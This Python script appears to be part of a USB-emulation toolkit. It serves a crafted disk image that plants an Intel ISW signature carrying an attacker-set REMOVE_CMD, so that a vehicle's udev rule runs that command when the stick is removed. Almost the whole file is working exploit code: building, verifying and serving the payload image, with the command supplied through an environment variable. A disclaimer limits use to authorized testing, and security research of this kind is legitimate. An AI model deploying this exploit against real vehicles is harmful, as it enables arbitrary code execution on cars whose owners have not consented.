#!/usr/bin/env python3
"""Tesla-style Intel ISW REMOVE_CMD USB stick emulation for FD21C.

The vehicle's libblkid probes the whole disk at LBA N-2 for the 24-byte Intel
ISW signature.  The mounterd/blkid import path turns the `E:REMOVE_CMD=` line
into a udev environment variable; on removal, 50-udev-default.rules runs it:

    ACTION=="remove", ENV{REMOVE_CMD}!="", RUN+="$env{REMOVE_CMD}"

This device serves an MBR + FAT16 image whose last sectors are unallocated and
whose LBA N-2 carries that signature and the command.  It only provides the
USB device side; execution happens on the target build (affected 2026.26.x).

Run:
    python -m fd21c.runner --port COMx examples/tesla_isw.py
    python -m fd21c.runner --port COMx examples/tesla_isw.py disk.img

Env (set by the web console fields):
    FD21C_ISW_CMD       command for E:REMOVE_CMD (default marker)
    FD21C_ISW_SIZE_MIB  whole-disk size in MiB (default 32)
    FD21C_ISW_FS_MIB    FAT16 partition size in MiB (default 16)
    FD21C_ISW_IMAGE     image path (default base-images/tesla-isw.img)

Only use this against systems you own or are explicitly authorized to test.
"""

import os
import sys
from pathlib import Path

from facedancer import main

HERE = Path(__file__).resolve()
ROOT = HERE.parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

from make_isw_image import (  # noqa: E402
    DEFAULT_COMMAND, build_isw_image, verify_isw_image,
)
from umass import RawDiskImage, USBMassStorageDevice  # noqa: E402

TAG = "[TESLA-ISW]"
DEFAULT_IMAGE = ROOT / "base-images" / "tesla-isw.img"


def image_settings():
    command = os.environ.get("FD21C_ISW_CMD", DEFAULT_COMMAND)
    size_mib = int(os.environ.get("FD21C_ISW_SIZE_MIB", "32"))
    fs_mib = int(os.environ.get("FD21C_ISW_FS_MIB", "16"))
    explicit = os.environ.get("FD21C_ISW_IMAGE", "").strip()
    path = Path(explicit) if explicit else DEFAULT_IMAGE
    return path, command, size_mib, fs_mib, bool(explicit)


def ensure_image(path: Path, command: str, size_mib: int, fs_mib: int,
                 explicit: bool):
    """Build the image when missing/stale; verify a user-supplied image as-is."""

    if path.is_file():
        info = verify_isw_image(path)
        stale = (not explicit and
                 (info["command"] != command or
                  info["total_sectors"] != size_mib * 1024 * 1024 // 512))
        if not stale:
            print(f"{TAG} reusing {path} "
                  f"(ISW LBA {info['signature_lba']})", flush=True)
            return info
        print(f"{TAG} rebuilding {path}: command/size changed", flush=True)
    elif explicit:
        print(f"{TAG} building user image {path}", flush=True)

    data, info = build_isw_image(size_mib, command, fs_mib)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)
    checked = verify_isw_image(path)
    if checked["signature_sha256"] != info["signature_sha256"]:
        raise SystemExit("image readback mismatch")
    return checked


def create_device(image_path: Path):
    disk = RawDiskImage(str(image_path), 512, verbose=0)
    device = USBMassStorageDevice(disk)

    # FD21C power convention: TARGET senses VBUS only, no remote wakeup, 2 mA.
    for configuration in device.configurations.values():
        configuration.self_powered = True
        configuration.supports_remote_wakeup = False
        configuration.max_power = 2
    return device


def main_entry():
    path, command, size_mib, fs_mib, explicit = image_settings()
    info = ensure_image(path, command, size_mib, fs_mib, explicit)

    print(f"{TAG} image={path}", flush=True)
    print(f"{TAG} total_sectors={info['total_sectors']} "
          f"ISW_LBA={info['signature_lba']} "
          f"partition_end={info['partition_end_lba']}", flush=True)
    print(f"{TAG} REMOVE_CMD={info['command']}", flush=True)
    print(f"{TAG} signature_sha256={info['signature_sha256']}", flush=True)
    print(f"{TAG} 等待目标主机枚举；拔盘触发 remove 事件后才执行命令", flush=True)

    device = create_device(path)

    async def wait():
        await device.wait_for_host()
        print(f"{TAG} host configured the device", flush=True)

    main(device, wait())


if __name__ == "__main__":
    main_entry()
